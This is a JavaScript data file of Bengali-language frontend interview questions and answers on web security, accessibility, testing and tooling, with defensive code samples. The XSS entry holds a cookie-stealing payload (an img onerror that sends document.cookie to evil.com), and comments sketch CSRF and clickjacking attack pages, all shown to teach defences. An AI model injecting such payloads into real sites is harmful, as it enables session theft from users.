/* Frontend Interview 2027: সিকিউরিটি, Accessibility, টেস্টিং ও টুলিং */
QA.add('iq-fe', 'security', [
  { lv: 1, link: 'fe-xss', q: 'XSS কী? কীভাবে আটকাবে?',
    eg: 'দেয়ালে সাঁটা কাগজে লেখা “যে পড়বে সে চাবি দাও”। **শুধু পড়লে** ক্ষতি নেই, আদেশ ভেবে মানলে সর্বনাশ। Escape মানে লেখাকে লেখাই রাখা।',
    a: ['Cross-Site Scripting: hacker তোমার পাতায় নিজের script চালিয়ে দেয়, যেমন comment এর ভেতর `<script>` বা `onerror`। তারপর cookie, token বা ইউজারের হয়ে কাজ করতে পারে।',
      '- ইউজারের লেখা সবসময় escape করে দেখাও। React নিজেই করে, তবে `dangerouslySetInnerHTML` এ করে না।',
      '- HTML দেখাতেই হলে DOMPurify দিয়ে পরিষ্কার করো',
      '- `href` এ `javascript:` URL আটকাও',
      '- Content Security Policy (CSP) দাও, বাকি সব ফসকে গেলেও এটা আটকাবে',
      '- Token `httpOnly` cookie তে রাখো যাতে script পড়তে না পারে'],
    code: `const comment = '<img src=x onerror="fetch(\\'https://evil.com?c=\\' + document.cookie)">';

box.innerHTML = comment;                       // সর্বনাশ: কোড চললো
box.textContent = comment;                     // নিরাপদ: লেখা হিসেবেই দেখা গেলো
box.innerHTML = DOMPurify.sanitize(comment);   // HTML লাগবেই? onerror ছেঁটে ফেলা হলো` },
  { lv: 2, q: 'Content Security Policy (CSP) কী? Nonce কেন দরকার?',
    eg: 'বিয়েবাড়ির গেটে তালিকা না, আজকের **গোপন সংকেত**। যে সংকেত জানে সে ঢুকবে। চোর ভেতরে চিরকুট ছুঁড়ে দিলেও সংকেত জানে না, আর সংকেত প্রতিবার বদলায়।',
    a: ['একটা response header যা বলে দেয় পাতা কোথা থেকে script, style, ছবি লোড করতে পারবে। XSS হলেও অচেনা script চলবে না।',
      'আধুনিক নিয়ম হলো strict CSP: domain এর তালিকা না দিয়ে প্রতি request এ একটা এলোমেলো `nonce` দাও, শুধু সেই nonce ওয়ালা script চলবে। সাথে `strict-dynamic`। প্রথমে `Content-Security-Policy-Report-Only` দিয়ে চালিয়ে দেখো কী ভাঙে।'],
    code: `app.use((req, res, next) => {
  const nonce = crypto.randomBytes(16).toString('base64');   // প্রতি request এ নতুন
  res.locals.nonce = nonce;
  res.set('Content-Security-Policy',
    \`script-src 'nonce-\${nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'\`);
  next();
});
// <script nonce="<%= nonce %>">…</script>   চলবে
// চোরের ঢোকানো <script> এ nonce নেই, চলবে না` },
  { lv: 1, link: 'fe-csrf', q: 'CSRF কী? SameSite cookie কীভাবে সাহায্য করে?',
    eg: 'তোমার গলায় ব্যাংকের কার্ড। দুষ্টু লোক তোমাকে ঠেলে কাউন্টারে পাঠালো, হাতে চিরকুট “টাকা পাঠাও”। সে কার্ড চুরি করেনি, **তোমার হাত দিয়েই** কাজ করিয়েছে।',
    a: ['Cross-Site Request Forgery: ইউজার লগইন থাকা অবস্থায় অন্য সাইট লুকিয়ে তোমার সাইটে request পাঠায়, আর ব্রাউজার নিজে থেকে cookie জুড়ে দেয়।',
      '`SameSite=Lax` (এখন ডিফল্ট) হলে অন্য সাইট থেকে আসা POST এ cookie যায় না। সাথে CSRF token, `Origin` header check, আর GET দিয়ে কখনো কিছু বদলাবে না।'],
    code: `// evil.com এর লুকানো ফর্ম:
//   <form action="https://bank.com/transfer" method="post">…</form>  নিজে থেকেই submit

// bank.com এর প্রতিরক্ষা
res.cookie('sid', id, { httpOnly: true, secure: true, sameSite: 'lax' });

app.post('/transfer', (req, res) => {
  if (req.get('Origin') !== 'https://bank.com') return res.sendStatus(403);
  // …
});` },
  { lv: 1, link: 'fe-cors', q: 'CORS কী? CORS error কে ঠিক করে, frontend না backend?',
    eg: 'তুমি অন্য বাড়ির জিনিস চাইছ। **ব্রাউজার নামের দারোয়ান** আগে ওই বাড়িতে ফোন করে: “একে দেবো?” বাড়ি “হ্যাঁ” না বললে জিনিস তোমার হাতে আসে না। তাই ঠিক করতে হয় ওই বাড়িকেই।',
    a: ['Browser এর নিয়ম (same-origin policy): এক origin এর পাতা অন্য origin এর response পড়তে পারে না, যদি না সেই সার্ভার `Access-Control-Allow-Origin` দিয়ে অনুমতি দেয়।',
      'ঠিক করে সার্ভার। JSON পাঠানো বা custom header থাকলে ব্রাউজার আগে একটা `OPTIONS` preflight পাঠায়। CORS সিকিউরিটি দেয় ইউজারকে, সার্ভারকে না। curl দিয়ে যে কেউ API call করতে পারে।'],
    code: `// api.com এর সার্ভারে (frontend এ না)
app.use((req, res, next) => {
  if (req.get('Origin') === 'https://app.com') {
    res.set({
      'Access-Control-Allow-Origin': 'https://app.com',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Access-Control-Allow-Methods': 'GET, POST, PATCH, DELETE',
      Vary: 'Origin',
    });
  }
  if (req.method === 'OPTIONS') return res.sendStatus(204);   // preflight এর উত্তর
  next();
});` },
  { lv: 2, link: 'fe-token-refresh', q: 'Auth token কোথায় রাখবে? localStorage নাকি cookie?',
    eg: 'localStorage হলো টেবিলের খোলা ড্রয়ার, ঘরে যে ঢোকে সে-ই খুলতে পারে (যেকোনো script)। `httpOnly` cookie হলো **সিন্দুক**: ব্রাউজার নিজে নিয়ে যায়, কিন্তু কোনো script ভেতরে তাকাতে পারে না।',
    a: ['localStorage এ রাখলে যেকোনো XSS সেটা পড়ে নিতে পারে। নিরাপদ পথ: `httpOnly; Secure; SameSite` cookie তে session বা refresh token, script পড়তে পারে না।',
      'SPA তে প্রায়ই এভাবে হয়: কম মেয়াদের access token memory তে, আর refresh token httpOnly cookie তে। মেয়াদ শেষ হলে চুপচাপ নতুন নেয়। আরও ভালো হলো BFF (backend-for-frontend): token ব্রাউজারে আসেই না।'],
    code: `// সার্ভার: refresh token সিন্দুকে
res.cookie('refresh', token, { httpOnly: true, secure: true, sameSite: 'strict', path: '/auth' });

// ব্রাউজার: ছোট মেয়াদের access token শুধু memory তে
let access = null;
async function api(url, opt = {}) {
  const call = () => fetch(url, { ...opt, headers: { ...opt.headers, Authorization: 'Bearer ' + access } });
  let res = await call();
  if (res.status === 401) {
    access = (await (await fetch('/auth/refresh', { method: 'POST' })).json()).access;
    res = await call();
  }
  return res;
}` },
  { lv: 2, q: 'OAuth 2 আর OIDC তে PKCE কেন লাগে?',
    eg: 'কুরিয়ারে টাকা তোলার সময় একটা নোটের **অর্ধেক ছিঁড়ে** আগে পাঠিয়ে দিলে, বাকি অর্ধেক তোমার পকেটে। মাঝপথে কেউ রসিদ চুরি করলেও তার কাছে মিলে যাওয়া অর্ধেকটা নেই।',
    a: ['SPA বা মোবাইল app এ client secret লুকানো যায় না। PKCE তে app প্রতি login এ একটা গোপন `code_verifier` বানায়, তার hash পাঠায়। পরে code এর বদলে token নিতে আসল verifier দেখাতে হয়। কেউ মাঝপথে code চুরি করলেও কাজে লাগাতে পারে না।',
      'OAuth হলো অনুমতি (কী করতে পারবে), OIDC তার উপরে পরিচয় (কে তুমি, `id_token`)।'],
    code: `const b64 = (buf) => btoa(String.fromCharCode(...new Uint8Array(buf)))
  .replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=/g, '');

const verifier = b64(crypto.getRandomValues(new Uint8Array(32)));          // আমার অর্ধেক
const challenge = b64(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(verifier)));
sessionStorage.setItem('v', verifier);

// ১. login এ যাই: ?code_challenge=<challenge>&code_challenge_method=S256
// ২. ফিরে এসে token নিই: code + code_verifier=<verifier>, সার্ভার মিলিয়ে দেখে` },
  { lv: 2, q: 'Passkey (WebAuthn) কী? কেন password এর চেয়ে ভালো?',
    eg: 'Password হলো কানে কানে বলা **গোপন কথা**: নকল লোককেও বলে ফেলতে পারো। Passkey হলো এমন চাবি যা শুধু **আসল দরজার তালাতেই ঢোকে**। নকল দরজায় তুমি চাইলেও লাগবে না।',
    a: ['Passkey তে ডিভাইস একজোড়া key বানায়। Private key ডিভাইসেই থাকে (আঙুল বা মুখ দিয়ে খোলে), সার্ভার শুধু public key রাখে।',
      'Phishing এ কাজ হয় না, কারণ key শুধু আসল domain এ কাজ করে। সার্ভার hack হলেও চুরির মতো password নেই। এখন প্রায় সব বড় সাইট আর সব প্ল্যাটফর্মে আছে।'],
    code: `const cred = await navigator.credentials.create({
  publicKey: {
    challenge: fromServer.challenge,                 // সার্ভারের দেওয়া এলোমেলো bytes
    rp: { id: 'example.com', name: 'Example' },      // শুধু এই domain এ কাজ করবে
    user: { id: userId, name: 'rafi@mail.com', displayName: 'Rafi' },
    pubKeyCredParams: [{ type: 'public-key', alg: -7 }, { type: 'public-key', alg: -257 }],
  },
});
// সার্ভারে যায় শুধু public key। Private key ফোন থেকে কখনো বেরোয় না` },
  { lv: 3, q: 'npm supply chain attack থেকে কীভাবে বাঁচবে?',
    eg: 'তুমি নিজে তালা দিয়েছ, কিন্তু রান্নার মসলা আসে ৮০০টা অচেনা দোকান থেকে। **একটা দোকানে** কেউ বিষ মেশালেই সেটা তোমার থালায়।',
    a: ['২০২৫ এ জনপ্রিয় npm package hack হয়ে ক্ষতিকর কোড ছড়ানোর কয়েকটা বড় ঘটনা ঘটেছে, এমনকি নিজে নিজে ছড়ানো worm ও। তাই এখন এটা সাধারণ ইন্টারভিউ প্রশ্ন।',
      '- Lockfile commit করো, CI তে `npm ci`',
      '- নতুন version আসার সাথে সাথে না নিয়ে কয়েক দিন অপেক্ষা (minimum release age)',
      '- Install script বন্ধ রাখো যেখানে দরকার নেই',
      '- Dependency কম রাখো, ছোট কাজে নিজে লেখো',
      '- `npm audit`, Dependabot/Renovate, package provenance দেখো',
      '- CI এর token কম অনুমতির আর কম মেয়াদের'],
    code: `# .npmrc
ignore-scripts=true          # install এর সময় অচেনা কোড চলবে না
save-exact=true              # ঠিক এই version, "প্রায় এই" না

# pnpm-workspace.yaml
minimumReleaseAge: 4320      # ৩ দিনের কম বয়সী version নেবে না (মিনিটে)

# CI তে
npm ci                       # lockfile এ যা আছে হুবহু তাই
npm audit signatures         # package সত্যিই registry র সই করা কি না` },
  { lv: 2, q: 'Clickjacking কী? কীভাবে আটকাবে?',
    eg: '“পুরস্কার নাও” বাটনের উপরে কেউ **স্বচ্ছ কাচ** বসিয়েছে, কাচে আছে তোমার ব্যাংকের “টাকা পাঠাও” বাটন। তুমি ভাবছ পুরস্কার চাপছ, আসলে চাপছ কাচ।',
    a: ['তোমার সাইটকে অদৃশ্য iframe এ বসিয়ে ইউজারকে দিয়ে ভুল জায়গায় click করানো, যেমন “টাকা পাঠাও” বাটনে।',
      'আটকাতে header দাও: `Content-Security-Policy: frame-ancestors \'self\'` (পুরনো উপায় `X-Frame-Options: DENY`)।'],
    code: `// চোরের পাতা:
//   <iframe src="https://bank.com/transfer" style="opacity:0; position:absolute"></iframe>
//   <button>🎁 পুরস্কার নাও</button>

// bank.com বলে দিলো: আমাকে কেউ iframe এ বসাতে পারবে না
app.use((req, res, next) => {
  res.set('Content-Security-Policy', "frame-ancestors 'self'");
  next();
});` },
]);

QA.add('iq-fe', 'a11y', [
  { lv: 1, link: 'fe-semantic', q: 'Semantic HTML কেন জরুরি?',
    eg: 'চোখ বন্ধ করে স্কুলে লাইব্রেরি খুঁজছ। দরজায় **নাম লেখা** থাকলে এক লাফে পৌঁছাবে, সব দরজা একই রকম হলে একটা একটা করে খুলতে হবে।',
    a: ['`<button>`, `<nav>`, `<main>`, `<label>` এর মতো সঠিক tag দিলে screen reader বোঝে কোনটা কী, keyboard এ নিজে থেকে কাজ করে, SEO ভালো হয়।',
      '`<div onClick>` দিলে focus হয় না, Enter এ চলে না, screen reader বাটন বলে না। এসব হাতে যোগ করতে হয়, আর প্রায়ই ভুল হয়।'],
    code: `<!-- খারাপ: focus হয় না, Enter চলে না, কেউ জানে না এটা বাটন -->
<div class="btn" onclick="save()">সেভ</div>

<!-- ঠিক করতে গেলে এত কিছু -->
<div role="button" tabindex="0" onclick="save()" onkeydown="…">সেভ</div>

<!-- অথবা শুধু এটুকু -->
<button onclick="save()">সেভ</button>` },
  { lv: 2, q: 'ARIA কখন ব্যবহার করবে? প্রথম নিয়ম কী?',
    eg: 'ARIA হলো দরজায় লাগানো **স্টিকার**, দরজা না। দেয়ালে “দরজা” লেখা স্টিকার লাগালে মানুষ গিয়ে ধাক্কা খাবে। আসল দরজা থাকলে স্টিকার লাগে না।',
    a: ['ARIA এর প্রথম নিয়ম: native HTML দিয়ে হলে ARIA দিও না। ভুল ARIA, ARIA না থাকার চেয়েও খারাপ।',
      'লাগে যখন HTML এ এমন জিনিস নেই: tabs (`role="tablist"`), combobox, `aria-expanded`, `aria-live` দিয়ে পরিবর্তন জানানো, `aria-label` দিয়ে শুধু-আইকন বাটনের নাম।'], link: 'fe-live-region',
    code: `<!-- স্টিকার দরকার: আইকনের নাম নেই, আর খোলা না বন্ধ জানাতে হবে -->
<button aria-label="মেনু" aria-expanded="false" aria-controls="nav">☰</button>
<nav id="nav" hidden>…</nav>

<!-- স্টিকার দরকার নেই: <nav> নিজেই navigation -->
<nav role="navigation">…</nav>` },
  { lv: 2, link: 'fe-focus-trap', q: 'Modal এর accessibility কীভাবে ঠিক রাখবে?',
    eg: 'অন্ধকারে টর্চ (focus) নিয়ে নতুন ঘরে ঢুকলে টর্চও সাথে নাও, দেয়াল ভেদ করে আলো যেন বাইরে না যায়, আর বেরিয়ে **যেখানে ছিলে** সেখানেই ফেরো।',
    a: ['- খুললে focus modal এর ভেতরে যাবে',
      '- Tab ভেতরেই ঘুরবে (focus trap), পেছনের পাতা `inert`',
      '- Esc চাপলে বন্ধ',
      '- বন্ধ হলে focus আগের বাটনে ফিরবে',
      '- একটা শিরোনাম দিয়ে নাম দেওয়া (`aria-labelledby`)',
      'Native `<dialog>` আর `showModal()` এর অনেকটাই নিজে করে দেয়।'],
    code: `<button id="open">মুছে ফেলো</button>

<dialog id="d" aria-labelledby="t">
  <h2 id="t">সত্যিই মুছবে?</h2>
  <form method="dialog">
    <button value="no" autofocus>না</button>
    <button value="yes">হ্যাঁ, মোছো</button>
  </form>
</dialog>

<script>
  open.onclick = () => d.showModal();          // focus ভেতরে, পেছনটা নিষ্ক্রিয়, Esc এ বন্ধ
  d.onclose = () => { if (d.returnValue === 'yes') remove(); };   // focus নিজেই ফেরে
</script>` },
  { lv: 1, link: 'fe-contrast', q: 'রঙের contrast এর নিয়ম কী?',
    eg: 'ডিজাইনারের দামি মনিটরে হালকা ছাই লেখা সুন্দর। দুপুরের রোদে বাসে বসে সস্তা ফোনে **কিছুই দেখা যায় না**।',
    a: ['WCAG AA অনুযায়ী সাধারণ লেখায় অন্তত 4.5:1, বড় লেখায় 3:1। বাটনের border বা আইকনের মতো UI জিনিসেও 3:1।',
      'আর শুধু রঙ দিয়ে তথ্য দিও না (যেমন শুধু লাল দিয়ে error), সাথে আইকন বা লেখা দাও।'],
    code: `const lum = (hex) => {
  const [r, g, b] = [1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16) / 255)
    .map((v) => (v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4));
  return 0.2126 * r + 0.7152 * g + 0.0722 * b;
};
const contrast = (a, b) => {
  const [hi, lo] = [lum(a), lum(b)].sort((x, y) => y - x);
  return +((hi + 0.05) / (lo + 0.05)).toFixed(2);
};
console.log(contrast('#777777', '#ffffff')); // 4.48
console.log(contrast('#666666', '#ffffff')); // 5.74` },
  { lv: 2, q: 'Accessibility কীভাবে টেস্ট করবে?',
    eg: 'গাড়ির সব যন্ত্র ঠিক আছে কি না মেশিন বলতে পারে, কিন্তু **চালাতে কেমন** সেটা জানতে নিজে চালাতে হয়। দুই মিনিট মাউস সরিয়ে রাখো, শুধু Tab চেপে নিজের সাইটে কিছু কিনে দেখো।',
    a: ['- Automated: axe (Playwright বা jest-axe এ), Lighthouse। মোটামুটি ৩০–৪০% সমস্যা ধরে।',
      '- Keyboard: মাউস রেখে শুধু Tab, Enter, Esc দিয়ে পুরো কাজ করে দেখো। Focus দেখা যায় তো?',
      '- Screen reader: Mac এ VoiceOver, Windows এ NVDA দিয়ে মূল কাজগুলো',
      '- 200% zoom আর বড় font এ ভেঙে যায় কিনা'],
    code: `import AxeBuilder from '@axe-core/playwright';

test('checkout পাতা accessible', async ({ page }) => {
  await page.goto('/checkout');
  const { violations } = await new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa']).analyze();
  expect(violations).toEqual([]);

  await page.keyboard.press('Tab');                       // মাউস ছাড়া
  await expect(page.getByRole('link', { name: 'মূল অংশে যাও' })).toBeFocused();
});` },
  { lv: 2, q: 'Accessibility এখন কি আইনগত বাধ্যবাধকতা?',
    eg: 'একসময় বিল্ডিংয়ে হুইলচেয়ারের ঢালু পথ ছিল ভদ্রতা, এখন **আইন**। ওয়েবসাইটও সেই পথে। আর ঢালু পথ শেষে বানাতে গেলে সিঁড়ি ভাঙতে হয়, শুরুতে রাখলে প্রায় বিনা খরচে।',
    a: ['হ্যাঁ, বাড়ছে। European Accessibility Act ২০২৫ এর জুন থেকে চালু: EU তে বিক্রি করা অনেক digital পণ্য আর সেবাকে accessible হতে হবে। আমেরিকায় ADA নিয়ে মামলা অনেক।',
      'মান হিসেবে সাধারণত WCAG 2.2 AA ধরা হয়। 2.2 তে নতুন যোগ হয়েছে: focus যেন ঢেকে না যায়, টানা (drag) ছাড়াও করার উপায়, ছোট টার্গেট না (অন্তত 24×24px)।'],
    code: `/* WCAG 2.2 এর নতুন দুইটা শর্ত, কয়েক লাইনেই */
.icon-btn { min-width: 24px; min-height: 24px; }      /* আঙুল পড়ার মতো বড় */

html { scroll-padding-top: 80px; }                    /* sticky header যেন focus ঢেকে না দেয় */
:focus-visible { outline: 3px solid #1d4ed8; outline-offset: 2px; }` },
]);

QA.add('iq-fe', 'testing', [
  { lv: 1, link: 'fe-test-trophy', q: 'Frontend এ কী কী ধরনের টেস্ট লেখো? Testing trophy কী?',
    eg: 'সাইকেল বানিয়ে নাটবল্টু আলাদা দেখলে (unit), চাকা-চেইন একসাথে ঘোরালে (integration), রাস্তায় চালালে (E2E)। প্রতিটা নাট ঠিক থেকেও চেইন চাকায় না লাগলে সাইকেল চলে না, তাই **মাঝেরটায় লাভ বেশি**।',
    a: ['- **Static**: TypeScript, lint, সবচেয়ে সস্তা',
      '- **Unit**: ছোট function বা hook',
      '- **Integration**: কয়েকটা component একসাথে, ইউজারের মতো করে। সবচেয়ে বেশি লাভ এখানে।',
      '- **E2E**: আসল ব্রাউজারে পুরো যাত্রা (login, checkout)। কম, কিন্তু জরুরি পথগুলো',
      'Trophy এর কথা: integration টেস্ট সবচেয়ে বেশি, কারণ কম খরচে সবচেয়ে বেশি ভরসা এখান থেকেই পাওয়া যায়।'],
    code: `// unit
expect(total([{ price: 50, qty: 2 }])).toBe(100);

// integration: কয়েকটা component মিলে, ইউজারের চোখে
render(<Cart items={[{ name: 'বই', price: 50, qty: 1 }]} />);
await userEvent.click(screen.getByRole('button', { name: 'আরেকটা যোগ করো' }));
expect(screen.getByText('মোট: ১০০ টাকা')).toBeVisible();

// E2E: আসল ব্রাউজারে শুধু জরুরি পথ, যেমন login থেকে checkout` },
  { lv: 1, link: 'fe-rtl-query', q: 'React Testing Library এর মূল দর্শন কী?',
    eg: 'গাড়ির পরীক্ষা নিচ্ছ। চালক দেখে স্টিয়ারিং, ব্রেক, গতি। ইঞ্জিনের ভেতরের **তারের রঙ** দেখে পরীক্ষা নিলে, তার বদলালেই পরীক্ষা ফেল, অথচ গাড়ি ঠিকই চলছে।',
    a: ['“ইউজার যেভাবে ব্যবহার করে, টেস্টও সেভাবে।” ভেতরের state বা class name না দেখে, স্ক্রিনে যা দেখা যায় তা দিয়ে খোঁজো।',
      'Query এর ক্রম: `getByRole` (সবচেয়ে ভালো, accessibility ও check হয়ে যায়), `getByLabelText`, `getByText`, শেষে `getByTestId`। `userEvent` দিয়ে আসল ইউজারের মতো টাইপ আর click।'],
    code: `// খারাপ: ভেতরের গঠন ধরে, class বদলালেই ভাঙবে
container.querySelector('.btn-primary > span').click();

// ভালো: ইউজার যেভাবে খোঁজে
render(<Login />);
await userEvent.type(screen.getByLabelText('ইমেইল'), 'rafi@mail.com');
await userEvent.click(screen.getByRole('button', { name: 'লগইন' }));
expect(await screen.findByText('স্বাগতম, রাফি')).toBeVisible();` },
  { lv: 2, q: 'Vitest নাকি Jest? কেন?',
    eg: 'রান্নাঘর একটা, কিন্তু খাবার চেখে দেখার জন্য **আলাদা আরেকটা রান্নাঘর** বানাতে হতো (Jest এর নিজের config)। Vitest একই রান্নাঘরে বসে চাখে।',
    a: ['নতুন প্রজেক্টে সাধারণত Vitest: Vite এর config আর transform ই ব্যবহার করে, ESM আর TypeScript এ বাড়তি সেটআপ লাগে না, অনেক দ্রুত, আর API প্রায় Jest এর মতো, তাই সরানো সহজ।',
      'Browser mode এ আসল ব্রাউজারে component টেস্টও চালানো যায়। পুরনো বড় প্রজেক্টে Jest চলতে থাকলে জোর করে বদলানোর দরকার নেই।'],
    code: `// vite.config.ts: app আর টেস্টের একই config
export default defineConfig({
  plugins: [react()],
  test: { environment: 'jsdom', globals: true },
});

// Jest থেকে সরানো প্রায় শুধু নাম বদল
import { vi } from 'vitest';
const save = vi.fn();        // আগে: jest.fn()` },
  { lv: 2, q: 'Playwright দিয়ে E2E টেস্ট flaky হয় কেন? কীভাবে ঠিক করবে?',
    eg: 'বন্ধুকে বললে “৫ মিনিট পর দরজায় দাঁড়িও”। কখনো সে আগে আসে, কখনো পরে। তার চেয়ে বলো “**বেল বাজলে** দরজা খুলো”। সময় না, ঘটনার জন্য অপেক্ষা।',
    a: ['সাধারণ কারণ: নির্দিষ্ট সময় অপেক্ষা (`waitForTimeout`), দুর্বল selector, কয়েকটা টেস্টের একই ডেটা ব্যবহার করা, আসল third-party সার্ভিসের উপর ভরসা করা।',
      '- Playwright এর auto-wait আর web-first assertion (`await expect(locator).toBeVisible()`)',
      '- `getByRole` এর মতো স্থির locator',
      '- প্রতিটা টেস্টের নিজের ডেটা আর ইউজার',
      '- বাইরের API mock করো (`page.route`)',
      '- Trace viewer দিয়ে fail এর কারণ দেখো'],
    code: `// flaky: কখনো ২ সেকেন্ডে হয়, কখনো হয় না
await page.click('.btn-3');
await page.waitForTimeout(2000);
expect(await page.locator('.msg').isVisible()).toBe(true);

// স্থির: ঘটনা ঘটা পর্যন্ত নিজেই অপেক্ষা করে
await page.route('**/api/pay', (r) => r.fulfill({ json: { ok: true } }));
await page.getByRole('button', { name: 'টাকা দাও' }).click();
await expect(page.getByText('পেমেন্ট হয়ে গেছে')).toBeVisible();` },
  { lv: 2, q: 'MSW কী? কেন fetch mock করার চেয়ে ভালো?',
    eg: 'নাটকের মহড়ায় অভিনেতার মুখ বন্ধ করে দিও না (`fetch` mock)। অভিনেতা আসল সংলাপই বলুক, শুধু **ফোনের ওপাশে** একজন নকল লোক বসে উত্তর দিক।',
    a: ['Mock Service Worker network লেভেলে request ধরে নকল উত্তর দেয়। তোমার কোড আসল `fetch` ই call করে, তাই কোডে কিছু বদলাতে হয় না।',
      'একই handler টেস্ট, Storybook আর local dev এ ব্যবহার করা যায়। Backend তৈরি না থাকলেও frontend এগোতে পারে।'],
    code: `import { http, HttpResponse } from 'msw';
import { setupServer } from 'msw/node';

const server = setupServer(
  http.get('/api/user', () => HttpResponse.json({ name: 'Rafi' })),
);
beforeAll(() => server.listen());
afterEach(() => server.resetHandlers());
afterAll(() => server.close());

test('সার্ভার ভাঙলে বার্তা দেখায়', async () => {
  server.use(http.get('/api/user', () => new HttpResponse(null, { status: 500 })));
  render(<Profile />);
  expect(await screen.findByRole('alert')).toBeVisible();
});` },
  { lv: 2, link: 'fe-bundler', q: 'Vite কেন এত দ্রুত? এখন কী বদলাচ্ছে?',
    eg: 'পুরনো টুল অতিথি আসার আগেই মেনুর সব পদ রাঁধে। Vite সাথে সাথে দরজা খোলে, **যে যা চায় শুধু সেটা** রাঁধে।',
    a: ['Dev এ Vite পুরো app bundle করে না। ব্রাউজারকে সরাসরি ES module দেয়, যে ফাইল চাওয়া হয় শুধু সেটা transform করে। তাই সাথে সাথে চালু হয়, আর HMR দ্রুত।',
      'এখন Vite এর নিচে Rust এ লেখা Rolldown আসছে (dev আর build এ একই engine), সাথে Oxc এর parser আর linter। মোট কথা: JS টুলিং দ্রুত Rust আর Go তে চলে যাচ্ছে।'],
    code: `// dev এ ব্রাউজার নিজেই একটা একটা করে চায়:
//   GET /src/main.jsx     → Vite শুধু এটা transform করে দেয়
//   GET /src/App.jsx      → তারপর এটা
//   Settings.jsx          → কেউ settings এ যায়নি, তাই ছোঁয়াই হয়নি

// একটা ফাইল বদলালে শুধু সেটাই আবার যায় (HMR), state থেকে যায়
if (import.meta.hot) import.meta.hot.accept();` },
  { lv: 2, q: 'Monorepo কখন নেবে? কোন টুল?',
    eg: 'তিন ভাই এক বাড়িতে থাকলে চিনি **একবার** কিনলেই হয়, আলাদা থাকলে তিনবার। তবে এক বাড়িতে সকালে বাথরুমের লাইন লম্বা (CI), তাই নিয়ম লাগে।',
    a: ['যখন কয়েকটা app আর shared package (UI kit, type, config) একসাথে বদলায়। সুবিধা: এক PR এ সব বদলানো, এক version এর dependency। অসুবিধা: CI ধীর হতে পারে, অনুমতি ভাগ করা কঠিন।',
      'টুল: pnpm workspace + Turborepo বা Nx। দরকারি জিনিস হলো cache আর “শুধু যা বদলেছে” সেটা build/test করা।'],
    code: `// ফোল্ডার: apps/web  apps/admin  packages/ui  packages/types

// apps/web/package.json: পাশের ফোল্ডার থেকেই নেয়
{ "dependencies": { "@acme/ui": "workspace:*" } }

// turbo.json: ui আগে build, আর যা বদলায়নি তা cache থেকে
{ "tasks": { "build": { "dependsOn": ["^build"], "outputs": ["dist/**"] } } }

// শুধু যা বদলেছে:  turbo run test --affected` },
  { lv: 1, link: 'fe-cicd', q: 'একটা ভালো frontend CI pipeline এ কী কী থাকে?',
    eg: 'খেলনার কারখানার বেল্ট। প্রতিটা ধাপে একজন পরীক্ষক, কেউ **লাল বাতি** জ্বালালে বেল্ট থামে। দ্রুত পরীক্ষাগুলো আগে, যাতে ভুলের খবর এক মিনিটেই আসে।',
    a: ['- Install (cache সহ), type check, lint',
      '- Unit আর integration টেস্ট',
      '- Build, আর bundle size budget',
      '- প্রতিটা PR এর জন্য preview deploy',
      '- জরুরি পথে E2E, accessibility check, Lighthouse',
      '- Merge হলে deploy, feature flag দিয়ে ধীরে ধীরে চালু, সমস্যা হলে দ্রুত rollback'],
    code: `# .github/workflows/ci.yml
on: pull_request
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
      - uses: actions/setup-node@v5
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npx tsc --noEmit && npm run lint   # দ্রুত, আগে
      - run: npm test
      - run: npm run build
      - run: npx size-limit                      # bundle বেশি বড় হলে লাল
      - run: npx playwright test                 # ধীর, সবার শেষে` },
]);
